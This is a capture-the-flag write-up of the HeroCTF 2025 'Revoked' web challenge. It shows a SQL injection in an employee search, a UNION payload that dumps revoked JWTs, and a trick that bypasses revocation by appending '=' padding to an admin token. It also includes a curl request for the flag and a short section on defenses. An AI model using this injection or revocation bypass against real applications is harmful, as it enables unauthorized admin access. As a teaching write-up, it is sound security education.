# Revoked - HeroCTF 2025 Web Challenge

**Difficulty:** Medium
**Flag:** `Hero{N0t_th4t_r3v0k3d_ec6dcf0ae6ae239c4d630b2f5ccb51bb}`

## The Setup

We're given a basic employee directory web app. You can register, login, search employees, and there's an admin panel that shows the flag - but only if you're an admin.

The description says the company was too cheap to buy a proper solution, so an intern built a "homemade" one. Red flag right there.

## Finding the Vulnerabilities

Looking at the code, two things jumped out:

### 1. SQL Injection (the obvious one)

The employee search has a classic SQL injection:

```python
cursor.execute(
    f"SELECT id, name, email, position FROM employees WHERE name LIKE '%{query}%'"
)
```

User input goes straight into the query. Oops.

### 2. The Token Revocation System (the sneaky one)

When you logout, your JWT token gets added to a "revoked tokens" table. Next time you try to use it, the app checks:

```python
revoked = conn.execute(
    "SELECT id FROM revoked_tokens WHERE token = ?", (token,)
).fetchone()
```

If your token is in that table, you're out. Simple enough, right?

## The Attack

### Step 1: Find an Admin Token

Using the SQL injection, I dumped the revoked tokens table:

```
/employees?query=xyz' UNION SELECT id,token,3,4 FROM revoked_tokens--
```

And there it was - a revoked admin JWT just sitting there:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwiaXNfYWRtaW4iOjEsImlzc3VlZCI6MTc2NDM3MDQwNC41MzcyMTh9.dt_Moo7t2Pv3GfF9ChkjW1MOB1-G4l_wuNEsw8oeLdc
```

Problem is, it's revoked. If I use it as-is, the app will reject it.

### Step 2: The Bypass (the clever bit)

Here's where it gets fun. JWTs use base64 encoding, and base64 has this thing with padding - you're supposed to add `=` signs at the end to make the length divisible by 4, but most systems just ignore them.

So what happens if I add `=` to the end of the token?

- The JWT library goes "yeah that's fine, same token" and validates it
- The database comparison goes "nope, `token` != `token=`, different strings"

The revocation check does an **exact string match**. By adding a single `=` to the end:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwiaXNfYWRtaW4iOjEsImlzc3VlZCI6MTc2NDM3MDQwNC41MzcyMTh9.dt_Moo7t2Pv3GfF9ChkjW1MOB1-G4l_wuNEsw8oeLdc=
```

The token is still valid, but it doesn't match the revoked entry. Boom - we're in.

### Step 3: Grab the Flag

```bash
curl "http://target/admin" -H "Cookie: JWT=<padded_token>"
```

And there's our flag on the admin panel.

## Takeaway

The intern's "homemade" revocation system failed because it relied on exact string matching. A proper system would:

- Parse the JWT first, then check if that specific token ID is revoked
- Use a token identifier (like `jti` claim) instead of the whole token string
- Not store valid admin tokens in a table that can be read via SQL injection

But hey, at least they saved money on that enterprise solution, right?
